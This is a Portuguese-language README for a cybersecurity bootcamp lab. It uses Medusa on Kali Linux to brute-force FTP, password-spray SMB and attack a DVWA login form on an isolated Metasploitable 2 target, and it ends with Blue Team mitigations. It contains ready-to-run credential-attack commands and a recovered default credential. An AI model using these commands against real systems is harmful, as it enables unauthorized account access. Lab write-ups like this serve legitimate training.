
# 🔐 Simulação de Ataques de Força Bruta com Medusa e Kali Linux

Projeto prático desenvolvido durante o bootcamp de Cibersegurança da **DIO (Digital Innovation One)**. O objetivo deste laboratório é simular cenários reais de auditoria de credenciais em um ambiente controlado e isolado, explorando falhas de autenticação em serviços de rede e aplicações web, além de documentar contramedidas defensivas aplicáveis em ambientes corporativos.

> ⚠️ **Aviso Ético e Legal:** Todos os testes e comandos documentados neste repositório foram executados exclusivamente em ambiente virtualizado local (rede isolada), sem interação com sistemas externos ou de terceiros, possuindo finalidade estritamente educacional.

---

## 🛠️ Arquitetura do Laboratório

O ambiente foi montado no **Oracle VM VirtualBox** utilizando configuração de **Rede Interna (`Host-Only`)** para garantir o isolamento completo do tráfego:

| Papel | Sistema Operacional | Endereço IP (Lab) | Função |
| :--- | :--- | :--- | :--- |
| **Auditor / Atacante** | Kali Linux | `192.168.56.102` | Execução de reconhecimento e testes com Medusa |
| **Alvo Vulnerável** | Metasploitable 2 / DVWA | `192.168.56.101` | Hospedagem de serviços FTP, SMB e aplicação Web |

---

## 📂 Estrutura do Repositório

```text
├── README.md
└── wordlists/
    ├── usuarios.txt
    └── senhas.txt
```

---

## 🧪 Cenários Executados

### 1. Força Bruta em Serviço FTP
Teste automatizado de dicionário direcionado a um usuário conhecido no servidor FTP (`porta 21`), avaliando a ausência de bloqueio por tentativas consecutivas.

```bash
medusa -h 192.168.56.101 -u msfadmin -P wordlists/senhas.txt -M ftp -t 4
```

* **Observação Técnica:** O serviço permitiu múltiplas requisições simultâneas sem atraso (*throttling*) ou bloqueio temporário, resultando na descoberta da credencial válida (`msfadmin:msfadmin`).

---

### 2. Password Spraying em SMB
Em vez de testar várias senhas em um único usuário (o que costuma disparar políticas de *account lockout*), foi aplicada a técnica de **Password Spraying**, testando uma senha padrão contra uma lista de usuários enumerados no serviço SMB (`porta 445`).

```bash
medusa -h 192.168.56.101 -U wordlists/usuarios.txt -p msfadmin -M smbnt -t 4
```

* **Observação Técnica:** A técnica demonstrou como senhas fracas ou padrão expõem contas válidas mesmo quando há restrições básicas de tentativas por usuário.

---

### 3. Automação de Tentativas em Formulário Web (DVWA)
Simulação de ataque automatizado contra uma interface de login web utilizando requisições HTTP `POST` e análise da resposta do servidor para identificar falhas de autenticação.

```bash
medusa -h 192.168.56.101 -U wordlists/usuarios.txt -P wordlists/senhas.txt -M web-form -m FORM:"/dvwa/login.php" -m DENY-SIGNAL:"Login failed" -m FORM-DATA:"post?username=&password=&Login=Login" -t 4
```

* **Observação Técnica:** Sem mecanismos de proteção na camada de aplicação (como CAPTCHA, tokens anti-CSRF validados por sessão ou limitação de taxa), o formulário respondeu imediatamente a cada tentativa automatizada.

---

## 🛡️ Recomendações de Mitigação (Blue Team)

Para neutralizar os vetores explorados neste laboratório em ambientes de produção, recomenda-se a aplicação das seguintes camadas de defesa:

* **Rate Limiting e Bloqueio Automático:** Implementar ferramentas como **Fail2ban** em servidores Linux e regras de limitação de requisições em WAFs/proxies reversos para bloquear IPs após falhas consecutivas.
* **Autenticação Multifator (MFA / 2FA):** Exigir um segundo fator de autenticação (TOTP ou chaves FIDO2/WebAuthn), tornando credenciais comprometidas insuficientes para o acesso.
* **Política de Senhas Fortes:** Bloquear o uso de senhas padrão, curtas ou presentes em listas públicas de vazamentos (*breached password protection*).
* **Monitoramento e Correlação de Logs:** Centralizar logs de autenticação (SSH, FTP, SMB e aplicações web) em um SIEM para detectar padrões de *brute force* e *password spraying* em tempo real.
